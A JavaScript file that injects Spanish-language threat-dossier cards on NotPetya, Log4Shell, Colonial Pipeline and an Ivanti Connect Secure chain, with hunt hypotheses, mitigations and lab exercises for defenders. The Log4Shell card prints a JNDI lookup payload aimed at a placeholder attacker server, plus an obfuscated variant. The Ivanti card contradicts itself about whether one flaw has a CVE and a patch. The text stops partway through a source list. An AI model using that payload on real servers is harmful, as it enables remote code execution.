/* Dossier de Amenazas · casos 12 · fichas en HTML dentro de #case-list. Formato fijo, sin acentos graves ni dólar seguido de llave (escríbelo como &#36;{). */
document.getElementById('case-list').insertAdjacentHTML('beforeend', String.raw`
        <details class="case" id="case-notpetya" data-ess="1" data-cat="apt" data-added="2026-09-15" data-year="2017">
          <summary>
            <span class="case-year mono">2017</span>
            <div class="case-head-main">
              <p class="case-name">NotPetya</p>
              <p class="case-summary">Se disfrazó de ransomware, pero su única función era destruir — la ciberarma más cara de la historia, con más de 10.000 millones de dólares en daños.</p>
              <div class="case-tags">
                <span class="tag tag-cat">APT / Ciberarma</span>
                <span class="tag tag-attck">T1195.002</span>
                <span class="tag tag-attck">T1210</span>
                <span class="tag tag-attck">T1003</span>
                <span class="tag tag-attck">T1485</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Ataque destructivo del 27 de junio de 2017, disfrazado de una variante del ransomware Petya pero funcionalmente un <strong>wiper</strong>. Atribuido formalmente por EEUU, Reino Unido y aliados al GRU ruso (grupo <strong>Sandworm</strong>) como ciberarma contra Ucrania — con daño colateral masivo en empresas globales por la naturaleza autopropagante del malware. Considerado el ciberataque más costoso económicamente de la historia hasta la fecha, con más de 10.000 millones USD en daños según una valoración de la Casa Blanca.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>Acceso inicial vía cadena de suministro (T1195.002): comprometió el sistema de actualizaciones de <strong>M.E.Doc</strong>, software de contabilidad fiscal casi obligatorio para operar en Ucrania, distribuyendo el payload como una actualización legítima y firmada a todos sus usuarios. Una vez dentro de una red, se propagaba con dos técnicas combinadas para máxima cobertura: <strong>EternalBlue</strong> (el mismo exploit de WannaCry, <code>CVE-2017-0144</code>) para máquinas sin parchear, y una versión modificada de <strong>Mimikatz</strong> para robar credenciales en texto claro de la memoria de máquinas ya comprometidas, reutilizándolas vía <strong>PsExec</strong>/WMIC para saltar a equipos totalmente parcheados — así alcanzaba incluso sistemas inmunes a EternalBlue. La "ransomware" era una fachada deliberadamente rota: cifraba el MBR y los archivos, pero generaba un ID de instalación aleatorio sin relación real con la clave de descifrado, así que <strong>pagar el rescate no podía recuperar nada</strong> — y la única dirección de contacto (un correo de Posteo) fue suspendida por el proveedor a las pocas horas, cerrando cualquier vía de comunicación incluso para quien quisiera pagar. La conclusión de los investigadores fue unánime: el objetivo era destruir, no monetizar.</p>
              <p>Las huellas en el host están bien documentadas por Talos, ESET y CISA. El componente principal llegaba como <code>perfc.dat</code> en <code>C:\Windows</code> y se ejecutaba con <code>rundll32.exe</code>, programaba un reinicio forzado con una tarea para activar el cifrado del MBR (T1053.005), vaciaba los registros de eventos (T1070.001) y copiaba su DLL a <code>ADMIN$</code> de cada equipo alcanzado antes de lanzarla con PsExec o WMIC (T1021.002 y T1047). El reinicio programado es la ventana defensiva, mientras el equipo no reinicia el disco sigue intacto.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p><strong>Maersk</strong> (mayor naviera de contenedores del mundo): pérdidas de 200-300 millones USD, con buena parte de su infraestructura de TI global reconstruida desde cero en días. <strong>Merck</strong> (farmacéutica): interrupción operativa severa. <strong>FedEx/TNT Express</strong>: ~400 millones USD de impacto en beneficios según su memoria anual de 2019. Otras víctimas: WPP, Rosneft, DLA Piper, Saint-Gobain, Mondelez. Dentro de Ucrania, paralizó cerca de un tercio de la actividad económica del país durante varios días, con el sistema de monitorización de radiación de la central de Chernóbil entre los sistemas afectados.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Actualizaciones de software de terceros con firma válida pero comportamiento anómalo inmediatamente posterior (conexiones SMB masivas, volcado de credenciales) — el mismo patrón de "confiar ciegamente en una actualización firmada" que después repetirían SolarWinds y XZ Utils; uso de Mimikatz/volcado de LSASS detectable por EDR; tráfico SMB lateral explosivo en un plazo de minutos, muy distinto al ritmo de un movimiento lateral manual.</p>
              <p>Hipótesis de caza 1, un equipo que recibe por SMB una DLL en <code>ADMIN$</code> y la ejecuta como servicio o por WMI desde otro equipo de la red en segundos, repetido en decenas de hosts a la vez. Fuentes de datos, Security 5145 sobre <code>ADMIN$</code>, Event ID 7045 por el servicio <code>PSEXESVC</code>, Security 4624 de tipo 3 con la misma cuenta privilegiada en muchos equipos en minutos y Sysmon Event ID 1 con <code>rundll32.exe</code> cargando <code>perfc.dat</code>.</p><p>Hipótesis de caza 2, la limpieza previa a la destrucción. Security 1102 y System 104 por el borrado de registros y Security 4698 por la tarea de reinicio recién creada. Cualquiera de estas señales en un equipo que todavía no ha reiniciado deja margen para apagarlo y salvar el disco.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Parcheo de EternalBlue/SMBv1 (disponible desde marzo de 2017, igual que en WannaCry); segmentación de red para limitar el alcance de un gusano de credenciales tipo Mimikatz+PsExec; restringir el software con capacidad de auto-actualización de terceros a la mínima superficie posible, y tratar su cadena de build/distribución como un activo crítico; backups verdaderamente offline e inmutables — la velocidad de propagación de NotPetya (horas, no días) hace que la detección en tiempo real sea insuficiente por sí sola como única defensa.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> emular desde K contra W la parte de propagación de NotPetya que se reproduce con seguridad, ejecución remota con credenciales reutilizadas, tarea de reinicio y borrado de registros, y cazar después en W cada huella</p><p><strong>Qué hace el atacante.</strong> entra por una actualización de software envenenada, roba credenciales en memoria y las reutiliza para copiar su DLL a <code>ADMIN$</code> de cada equipo y lanzarla por PsExec o WMI, también en equipos parcheados frente a EternalBlue. Después borra los registros, programa un reinicio y destruye el MBR. Deja servicios remotos efímeros, escrituras en <code>ADMIN$</code>, una tarea de reinicio y registros vaciados</p><div class="lb-meta"><span class="lb-base">Laboratorio K y W</span><span>60 min</span><span>8 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>Prepara W con una instantánea, Sysmon activo, la auditoría de recursos compartidos y de tareas programadas encendida y una cuenta de administrador local de laboratorio, y comprueba que SMBv1 está desactivado.</span></li><li><span>Desde K, con esa cuenta, ejecuta en W una orden inofensiva por SMB con <code>Impacket</code> y otra por WMI con <code>NetExec</code>, imitando el movimiento lateral con credenciales reutilizadas.</span></li><li><span>En W lanza las pruebas de <code>Atomic Red Team</code> para T1053.005 y T1070.001, con una tarea que solo abra un programa inofensivo y un registro de prueba.</span></li><li><span>Para la parte de EternalBlue, que no se reproduce de forma segura, usa los registros grabados de <code>EVTX-ATTACK-SAMPLES</code>.</span></li><li><span>Pasa los EVTX de W y los descargados por <code>Hayabusa</code> y localiza el 5145 sobre <code>ADMIN$</code>, el 7045 del servicio remoto, el 4698 de la tarea y el 1102 del borrado.</span></li><li><span>Escribe qué controles lo habrían frenado, segmentación, sin SMBv1 y cuentas de administrador local únicas con LAPS.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en W, un 4624 de tipo 3 desde K seguido de un 5145 sobre <code>ADMIN$</code> y un 7045 del servicio remoto, después un 4698 por la tarea y un 1102 por el registro vaciado, la secuencia que dejaba NotPetya en cada equipo antes de reiniciarlo.</p><p><strong>Cómo limpiar.</strong> restaura la instantánea de W y borra la tarea de prueba y los EVTX descargados.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> el informe de Talos sobre la cadena de M.E.Doc y la alerta TA17-181A de CISA, con sus indicadores.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://en.wikipedia.org/wiki/Petya_and_NotPetya" target="_blank" rel="noopener">Wikipedia — Petya and NotPetya</a></li>
                <li><a href="https://cisa.gov/ncas/alerts/TA17-181A" target="_blank" rel="noopener">CISA — Alert TA17-181A, Petya Ransomware</a></li>
                <li><a href="https://www.welivesecurity.com/2017/06/30/telebots-back-supply-chain-attacks-against-ukraine/" target="_blank" rel="noopener">ESET — TeleBots are back, supply-chain attacks against Ukraine</a></li>
                <li><a href="https://www.darkreading.com/threat-intelligence/white-house-russian-military-behind-notpetya-attacks/d/d-id/1331078" target="_blank" rel="noopener">Dark Reading — White House, Russian Military Behind NotPetya Attacks</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-log4shell" data-ess="1" data-cat="supply" data-added="2026-09-15" data-year="2021">
          <summary>
            <span class="case-year mono">2021</span>
            <div class="case-head-main">
              <p class="case-name">Log4Shell</p>
              <p class="case-summary">Una línea de texto en un campo de login bastaba para ejecutar código remoto en millones de servidores Java, por una función de logging que nadie auditaba.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Cadena de suministro</span>
                <span class="tag tag-attck">T1190</span>
                <span class="tag tag-attck">T1105</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Vulnerabilidad crítica (<code>CVE-2021-44228</code>, CVSS 10.0) descubierta por el equipo de seguridad de Alibaba Cloud y divulgada el 9 de diciembre de 2021, en <strong>Log4j</strong>, la librería de logging para Java más usada del ecosistema — presente, directa o indirectamente, en una fracción enorme del software empresarial y de consumo escrito en Java (desde Apache Struts y Solr hasta VMware vCenter y Minecraft). Es el caso de manual de riesgo de cadena de suministro de software abierto: no hace falta comprometer a nadie, basta con que el componente vulnerable esté ahí, heredado de una dependencia de una dependencia.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>Log4j incluía una función de "sustitución de lookups" que permitía que ciertas cadenas dentro de un mensaje de log se interpretaran y resolvieran dinámicamente — entre ellas, <strong>JNDI</strong> (Java Naming and Directory Interface), la API de Java para localizar recursos remotos por nombre. Si un atacante conseguía que cualquier cadena bajo su control acabara en un log de la aplicación —el campo "User-Agent" de una petición HTTP, un nombre de usuario en un login, cualquier input que la app registrase—, bastaba con una cadena como <code>&#36;{jndi:ldap://servidor-atacante.com/a}</code>. Log4j la interpretaba como una instrucción JNDI, se conectaba al servidor <strong>LDAP</strong> del atacante, descargaba una clase Java maliciosa y la ejecutaba — RCE completa, sin necesidad de autenticación ni de una vulnerabilidad de la propia aplicación: el fallo estaba en una librería de tercer nivel que ni los desarrolladores de la app sabían que usaban.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Explotación activa masiva desde las horas siguientes a la divulgación pública — escaneos automatizados contra internet entero en busca de aplicaciones vulnerables, seguidos de campañas de cryptomining, botnets y ransomware (Conti y Khonsari, entre otros, lo adoptaron casi de inmediato). La superficie de impacto fue tan amplia que muchas organizaciones tardaron semanas en siquiera inventariar dónde tenían Log4j oculto dentro de su propio software — el mismo problema estructural que el SBOM (visto en Equifax) intenta resolver.</p>
              <p>Casos con actor y víctima documentados. CrowdStrike describió a finales de diciembre de 2021 a Aquatic Panda intentando explotar Log4Shell en un VMware Horizon de una institución académica. En noviembre de 2022, el aviso conjunto AA22-320A de CISA y el FBI documentó a un actor patrocinado por Irán que entró en una agencia federal civil de EEUU por Log4Shell en un VMware Horizon sin parchear, desplegó el minero XMRig, instaló Ngrok como túnel inverso y robó credenciales, prueba de que un fallo de 2021 seguía abriendo puertas casi un año después.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Cadenas <code>&#36;{jndi:...}</code> (y sus variantes ofuscadas, como <code>&#36;{lower:j}ndi:ldap</code>, diseñadas para saltarse filtros ingenuos) en logs de aplicación o en cabeceras/campos de petición HTTP; conexiones salientes anómalas desde servidores de aplicación hacia puertos LDAP/RMI no habituales; reglas YARA/Sigma publicadas específicamente para el patrón de explotación.</p>
              <p>Hipótesis de caza 1, un proceso Java de servidor de aplicaciones, como <code>java</code>, <code>tomcat</code> o el <code>ws_TomcatService.exe</code> de VMware Horizon, que lanza <code>cmd</code>, <code>powershell</code>, <code>sh</code> o <code>curl</code>. Fuentes de datos, Sysmon Event ID 1 o auditd con <code>execve</code> y proceso padre.</p><p>Hipótesis de caza 2, conexiones salientes desde servidores de aplicación hacia LDAP, RMI o dominios de interacción usados por los escáneres. Fuentes de datos, Sysmon Event ID 3, Zeek <code>conn.log</code> y <code>dns.log</code> y las firmas de Emerging Threats para CVE-2021-44228. Tras el AA22-320A, buscar además <code>ngrok</code>, mineros y cuentas locales nuevas en servidores Horizon.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Actualizar a Log4j 2.17.1 o superior (versiones de parche anteriores, incluida la primera, dejaban rutas de explotación relacionadas sin cerrar); mitigación temporal mientras se parchea: <code>log4j2.formatMsgNoLookups=true</code> y eliminar la clase <code>JndiLookup</code> del classpath; reglas de WAF/filtrado de salida como capa adicional, nunca como sustituto del parche; y, de fondo, un inventario real de dependencias (SBOM) para saber en qué software propio o de terceros vive Log4j sin que nadie lo recuerde.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> lanzar desde K peticiones de prueba inertes con el patrón de los escaneos masivos de Log4Shell contra un servidor web de L, cazar esas cadenas y sus variantes ofuscadas en los logs, y comprobar con un escáner de dependencias qué imágenes llevan Log4j vulnerable</p><p><strong>Qué hace el atacante.</strong> barre internet mandando la cadena de lookup en cabeceras y campos que las aplicaciones registran, como el User-Agent, y espera a que un servidor Java vulnerable la interprete y se conecte a su infraestructura. Deja cadenas con jndi en los logs de acceso, a menudo ofuscadas, y conexiones salientes LDAP o RMI desde el servidor</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>45 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En L levanta un Nginx en Docker que registre cabeceras completas, sin ninguna aplicación Java detrás, para que las pruebas sean inertes.</span></li><li><span>Desde K envía con <code>curl</code> peticiones de prueba cuyo User-Agent imite el patrón de lookup y alguna variante ofuscada, apuntando a un dominio inexistente de labnet.</span></li><li><span>En L busca en el log de acceso las cadenas con jndi y sus variantes ofuscadas y escribe una regla Sigma o una búsqueda que las capture todas.</span></li><li><span>En L escanea con <code>trivy</code> o <code>grype</code> una imagen pública antigua que incluya Log4j 2.14 y una actual.</span></li><li><span>Si quieres ver una explotación completa, usa un log de honeypot público con intentos reales en vez de reproducirla.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en el log de Nginx de L, las peticiones de K con la cadena de lookup y sus variantes, tu regla capturándolas todas, y el CVE-2021-44228 en la imagen antigua y no en la nueva.</p><p><strong>Cómo limpiar.</strong> para y borra el contenedor de Nginx, las imágenes escaneadas y los logs.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> la guía de CISA sobre Log4Shell, el aviso AA22-320A y su lista de software afectado.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.huntress.com/threat-library/vulnerabilities/cve-2021-44228" target="_blank" rel="noopener">Huntress — CVE-2021-44228: Log4Shell (Apache Log4j RCE)</a></li>
                <li><a href="https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-356a" target="_blank" rel="noopener">CISA — AA21-356A, Mitigating Log4Shell and Other Log4j-Related Vulnerabilities</a></li>
                <li><a href="https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-320a" target="_blank" rel="noopener">CISA — AA22-320A, Iranian Government-Sponsored APT Actors Compromise Federal Network via Log4Shell</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-colonialpipeline" data-ess="1" data-cat="ransomware" data-added="2026-09-15" data-year="2021">
          <summary>
            <span class="case-year mono">2021</span>
            <div class="case-head-main">
              <p class="case-name">Colonial Pipeline</p>
              <p class="case-summary">Una sola contraseña filtrada, sin MFA, en una cuenta VPN olvidada — y medio Sureste de EEUU sin combustible.</p>
              <div class="case-tags">
                <span class="tag tag-cat">Ransomware</span>
                <span class="tag tag-attck">T1078</span>
                <span class="tag tag-attck">T1486</span>
                <span class="tag tag-attck">T1567.002</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Ataque de ransomware (6-12 de mayo de 2021) por el grupo RaaS <strong>DarkSide</strong> contra Colonial Pipeline, operador del mayor oleoducto de combustible refinado de EEUU (~45% del suministro de la Costa Este). El caso de referencia de cómo un incidente de TI convencional puede convertirse en una crisis nacional por decisión operativa, no por diseño del propio ataque.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>Acceso inicial (T1078 — Valid Accounts) mediante una única contraseña filtrada de una cuenta VPN <strong>inactiva</strong> que carecía de MFA — probablemente reutilizada por el empleado en otro servicio ya comprometido en una filtración previa, encontrada en un lote de credenciales circulando en la dark web. Con ese acceso, DarkSide exfiltró ~100 GB de datos (T1567.002 — doble extorsión: cifrado + amenaza de publicación) antes de desplegar el cifrador sobre los sistemas de <strong>facturación</strong> de la empresa — no sobre los sistemas de control operativo del oleoducto en sí, que nunca llegaron a comprometerse. La parte crítica y menos intuitiva del caso: Colonial Pipeline paró <em>todo</em> el oleoducto por precaución, no porque el ransomware afectara al proceso físico de bombeo, sino porque no podían facturar el combustible que movían y temían que el atacante pudiera pivotar desde TI hacia OT si no cortaban por lo sano.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Seis días de parada total provocaron compras de pánico y escasez de combustible en el Sureste de EEUU — el 87% de las gasolineras de Washington D.C. se quedaron sin suministro el 14 de mayo; el precio medio nacional superó los 3 USD/galón, el más alto desde 2014. Colonial pagó 75 BTC (~4,4 millones USD) en cuestión de horas con supervisión del FBI; la herramienta de descifrado entregada por DarkSide resultó tan lenta que la propia empresa restauró la mayoría de sistemas desde sus backups antes de terminar de usarla. El FBI recuperó después 63,7 BTC (el 84% del pago original, aunque solo ~2,3 millones USD por la caída del precio del Bitcoin entretanto) — una de las primeras recuperaciones exitosas de un pago de ransomware por parte de EEUU. DarkSide cerró su operación días después, alegando presión de las autoridades.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Inicio de sesión VPN exitoso desde una cuenta marcada como inactiva/sin uso reciente — una señal de alta confianza que rara vez se monitoriza activamente; exfiltración de grandes volúmenes de datos hacia almacenamiento en la nube justo antes del despliegue del cifrador (patrón estándar de doble extorsión); ausencia de MFA en cualquier cuenta con acceso remoto como hallazgo de auditoría por sí solo, sin esperar a un incidente para descubrirlo.</p>
              <p>Hipótesis de caza 1, una cuenta de VPN sin actividad en meses que se conecta con éxito al primer intento y, en minutos, aparece en inicios de sesión internos. Fuentes de datos, logs del concentrador VPN cruzados con la fecha del último uso de la cuenta, Security 4624 de tipo 3 y 10 desde el rango de direcciones de la VPN y Security 4768 y 4769 de esa cuenta en el controlador de dominio.</p><p>Hipótesis de caza 2, la fase de doble extorsión. Picos de salida de datos hacia almacenamiento en la nube desde servidores de ficheros, seguidos de servicios nuevos (Event ID 7045), borrado de instantáneas de volumen y limpieza de registros (Security 1102). El aviso AA21-131A de CISA y el FBI recoge las TTPs de DarkSide para construir las búsquedas.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>MFA obligatorio y sin excepciones en todo acceso remoto, incluidas cuentas legacy o "temporales" que nadie recuerda desactivar; rotación y desactivación de cuentas VPN inactivas como práctica de higiene básica, no solo de auditoría anual; segmentación real IT/OT para que una decisión de "por si acaso" no tenga que ser parar toda la operación física; planes de contingencia y comunicación pública preparados de antemano para infraestructura crítica — gran parte del pánico de compra se debió a la falta de información clara en las primeras horas, no a la escasez real.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> entrar desde K a una VPN de laboratorio en L con la contraseña de una cuenta inactiva sacada de una lista de filtraciones inventada, igual que en Colonial Pipeline, y cazar después ese inicio de sesión en los logs</p><p><strong>Qué hace el atacante.</strong> compra o encuentra en un volcado una contraseña reutilizada de una cuenta de VPN olvidada y sin MFA, entra con ella sin un solo fallo, roba datos y despliega el cifrador. Deja un inicio de sesión correcto de una cuenta que nadie usaba y, después, salida de datos y servicios nuevos</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>30 min</span><span>2 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>En L monta OpenVPN o WireGuard con dos usuarios de laboratorio y deja uno sin usar.</span></li><li><span>En K prepara una lista de credenciales inventada que incluya la contraseña del usuario inactivo, como si viniera de una filtración.</span></li><li><span>Conéctate desde K con el usuario activo y, después, con el inactivo usando la contraseña de la lista.</span></li><li><span>En L revisa el log de la VPN y escribe una regla que avise de inicios de sesión de cuentas sin actividad en treinta días.</span></li><li><span>Escribe un procedimiento para desactivar cuentas inactivas y exigir MFA.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> la conexión del usuario inactivo desde K en el log de la VPN de L y tu regla saltando.</p><p><strong>Cómo limpiar.</strong> para la VPN y borra los usuarios y la lista inventada.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> el informe de la audiencia del Senado de EEUU sobre Colonial Pipeline y el aviso AA21-131A de CISA.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://en.wikipedia.org/wiki/Colonial_Pipeline_ransomware_attack" target="_blank" rel="noopener">Wikipedia — Colonial Pipeline ransomware attack</a></li>
                <li><a href="https://www.cisa.gov/news-events/cybersecurity-advisories/aa21-131a" target="_blank" rel="noopener">CISA — AA21-131A, DarkSide Ransomware, Best Practices for Preventing Business Disruption</a></li>
                <li><a href="https://www.justice.gov/opa/pr/department-justice-seizes-23-million-cryptocurrency-paid-ransomware-extortionists-darkside" target="_blank" rel="noopener">DOJ — Department of Justice Seizes $2.3 Million in Cryptocurrency Paid to DarkSide</a></li>
              </ul>
            </div>
          </div>
        </details>
        <details class="case" id="case-ivanti-uta0576" data-cat="apt" data-added="2026-10-14" data-year="2026">
          <summary>
            <span class="case-year mono">2026</span>
            <div class="case-head-main">
              <p class="case-name">Ivanti Connect Secure — cadena UTA0576</p>
              <p class="case-summary">Tres fallos encadenados llevan de una petición sin autenticar a ejecución como root en el VPN appliance, sin dejar rastro en disco.</p>
              <div class="case-tags">
                <span class="tag tag-cat">APT / Ciberarma</span>
                <span class="tag tag-attck">T1190</span>
                <span class="tag tag-attck">T1068</span>
                <span class="tag tag-attck">T1558.003</span>
                <span class="tag tag-attck">T1110.003</span>
              </div>
            </div>
            <span class="case-caret">›</span>
          </summary>
          <div class="case-body">
            <div class="field">
              <p class="field-label">Qué es</p>
              <p>Cadena de tres vulnerabilidades de día cero en Ivanti Connect Secure, el VPN appliance de acceso remoto empresarial, explotada activamente desde el 3 de octubre de 2026 por un actor hasta entonces desconocido que Volexity rastrea como <strong>UTA0576</strong>. CISA confirmó la explotación activa e Ivanti publicó parche para uno de los tres fallos (<code>CVE-2026-104935</code>) el 13 de octubre; el de escalada de privilegios quedó entonces sin CVE ni parche público. Ivanti actualizó su aviso el 29 de octubre de 2026, asignó a ese fallo de escalada local CVE-2026-111357 y añadió CVE-2026-118527, un identificador predecible que permite a un usuario autenticado subir un fichero a una ruta conocida, como componente adicional de la cadena. Ambos se corrigen en las versiones 25.1.1.3 y 22.8R2.6, y CISA los añadió a su catálogo KEV el 30 de octubre. Según Rapid7, Volexity solo nombraba CVE-2026-104935 y CVE-2026-111357, así que CVE-2026-118527 es la pieza que faltaba frente a su informe.</p>
            </div>
            <div class="field">
              <p class="field-label">Cómo funciona</p>
              <p>El primer fallo es un bypass de autenticación en <code>welcome.cgi</code> — la URL apunta a un script de login público, pero la cabecera <code>X-DSCGI-PATH</code> redirige internamente la petición hacia un CGI protegido, así que la comprobación de autenticación mira la URL mientras el enrutamiento real sigue la cabecera. El segundo es un RCE en el manejador de subida <code>wu.cgi</code>, que escribe el fichero en disco antes de validar que sea un ZIP y lo borra si la validación falla; el atacante gana una <strong>condición de carrera</strong> enviando peticiones de ejecución en paralelo contra ese fichero temporal justo antes de que se elimine, logrando ejecutar un script Perl subido. El tercero, todavía sin CVE, abusa de <code>dsinvoked</code> — proceso que corre como root — parcheando en memoria una copia de una librería de Ivanti para redirigir una entrada de tarea de DSCache hacia Perl, y pidiéndole a <code>dsinvoked</code> que la ejecute, heredando sus privilegios. Al terminar, el exploit restaura la librería y la entrada de DSCache en memoria y borra las líneas correspondientes del debug log y del audit log de Linux, sin backdoor ni webshell persistente en disco, y sin que el Integrity Checker de Ivanti detectara la manipulación.</p>
            </div>
            <div class="field">
              <p class="field-label">Ejemplo real</p>
              <p>Volexity detectó la actividad a principios de octubre al investigar a un cliente de Network Security Monitoring; UTA0576 usó como infraestructura un VPS de Evoxt con un servidor OpenVPN activo entre el 30 de septiembre y el 7 de octubre. Tras el acceso inicial, robaron credenciales de la configuración del propio appliance y de tráfico LDAP, buscaron en Active Directory contraseñas LAPS y claves de recuperación BitLocker, hicieron Kerberoasting y password spraying, y capturaron tráfico en claro con un tcpdump renombrado como <code>dsstatmond</code>. Volexity valora con confianza media que el actor usó un LLM para el desarrollo del exploit y las tareas post-explotación, y con confianza baja que el motivo sea espionaje — a partir del perfil de las víctimas — y no delito común. La operación fue interrumpida antes de confirmar el objetivo final.</p>
            </div>
            <div class="field">
              <p class="field-label">Detección</p>
              <p>Hipótesis de caza — peticiones a <code>/dana-na/auth/url_default/welcome.cgi</code> cuya cabecera <code>X-DSCGI-PATH</code> no coincide con la URL solicitada, el patrón exacto del bypass. Fuentes de datos — revisar <code>/tmp/</code> en busca de los artefactos publicados por Volexity (<code>ml.py</code>, <code>rq5.py</code>, <code>mk.py</code>, <code>rr.py</code>, <code>sp_run.py</code>, <code>spray_hits.json</code>) y el directorio oculto <code>/data/.icscap/</code> con el proceso <code>dsstatmond</code>. No confiar en el Integrity Checker del propio appliance, hace falta forense de red y memoria para confirmar compromiso; tratar cualquier movimiento lateral iniciado desde el VPN appliance como señal de compromiso ya consumado.</p>
              <p>Indicadores ampliados recogidos por Rapid7 a partir de Volexity e Ivanti, la IP <code>108.165.147[.]64</code>, los ficheros <code>pu.txt</code> y <code>sp_out.txt</code> en <code>/tmp/</code>, <code>cap*</code> y <code>h.py</code> en <code>/data/.icscap/</code>, y los scripts <code>ics-root-run-inband-*.pl</code> e <code>ics-root-result-inband-*</code> en <code>/home/runtime/tmp/</code>. Revisar <code>/home/runtime/dlogs/debuglog</code> y <code>/var/log/audit/audit.log</code> en busca de huecos o líneas borradas de forma selectiva. Volexity publica la lista de IOCs y reglas YARA en su repositorio <code>volexity/threat-intel</code> de GitHub.</p>
            </div>
            <div class="field">
              <p class="field-label">Mitigación</p>
              <p>Aplicar el parche de Ivanti para <code>CVE-2026-104935</code> y actualizar a una versión corregida; vigilar la publicación del parche pendiente para el fallo de escalada de privilegios. Investigar cualquier appliance sospechoso antes de devolverlo a producción, reinstalar sin análisis forense previo destruye la evidencia. Rotar credenciales de dominio (LAPS, BitLocker, cuentas de servicio LDAP) si el appliance comprometido tenía visibilidad sobre ellas, aunque Ivanti no lo haya indicado de forma explícita.</p>
              <p>Actualizar a 25.1.1.3 o posterior, o a 22.8R2.6 en la rama 22.8, porque las versiones del 13 de octubre (25.1.1.2 y 22.8R2.5) no corrigen CVE-2026-111357 ni CVE-2026-118527. Ivanti recomienda pasar de la rama 22.8 a la 25.1.</p>
            </div>
            <div class="field">
              <p class="field-label">Para practicar</p>
              <div class="lb-prac"><p><strong>Resumen.</strong> reproducir en labnet el error de diseño del primer fallo, una comprobación de acceso que mira la URL mientras el enrutado real sigue una cabecera interna, atacarlo desde K y cazar después en el log cómo se ve</p><p><strong>Qué hace el atacante.</strong> envía a un script de login público una petición con una cabecera interna que el servidor usa para redirigirla a un CGI protegido, y la comprobación de login, que solo mira la URL pública, la deja pasar. Después encadena ejecución y escalada a root y borra sus líneas de los registros, sin dejar backdoor ni webshell persistente en disco. Deja peticiones a <code>welcome.cgi</code> con una cabecera que no cuadra con la URL y huecos en los logs</p><div class="lb-meta"><span class="lb-base">Laboratorio K y L</span><span>45 min</span><span>4 GB de RAM</span></div><p><strong>Cómo probarlo.</strong></p><ol><li><span>Lee el aviso de Ivanti y el informe de Volexity y apunta los indicadores.</span></li><li><span>En L monta Nginx con una ruta pública y otra protegida cuyo control de acceso solo compruebe la URL, mientras una cabecera interna decide a qué backend se enruta.</span></li><li><span>Desde K comprueba que la ruta protegida está cerrada y luego intenta alcanzarla a través de la pública añadiendo la cabecera interna, como hizo UTA0576.</span></li><li><span>En L revisa el log de Nginx con las cabeceras de cada petición y escribe una regla que avise cuando una cabecera interna llega desde fuera o no cuadra con la URL.</span></li><li><span>Añade la regla que bloquea cabeceras internas venidas de fuera y repite la prueba desde K.</span></li></ol><p class="lb-see"><strong>Qué deberías ver.</strong> en el log de L, las peticiones de K con la cabecera interna que no cuadra con la URL, tu regla avisando y, con el bloqueo, un 403.</p><p><strong>Cómo limpiar.</strong> para Nginx y borra la configuración de prueba.</p><p class="lb-sub"><strong>Sin instalar nada.</strong> el informe de Volexity sobre UTA0576, sus IOCs y reglas YARA en GitHub y el aviso de CISA.</p></div>
            </div>
            <div class="field">
              <p class="field-label">Fuentes</p>
              <ul class="sources">
                <li><a href="https://www.volexity.com/blog/2026/10/13/a-series-of-unauthenticated-events-chained-exploitation-of-ivanti-connect-secure-zero-days/" target="_blank" rel="noopener">Volexity — A Series of Unauthenticated Events</a></li>
                <li><a href="https://www.cisa.gov/news-events/alerts/2026/10/13/cisa-urges-patching-newly-exploited-vulnerability-ivanti-connect-secure" target="_blank" rel="noopener">CISA — Urges Patching Newly Exploited Vulnerability in Ivanti Connect Secure</a></li>
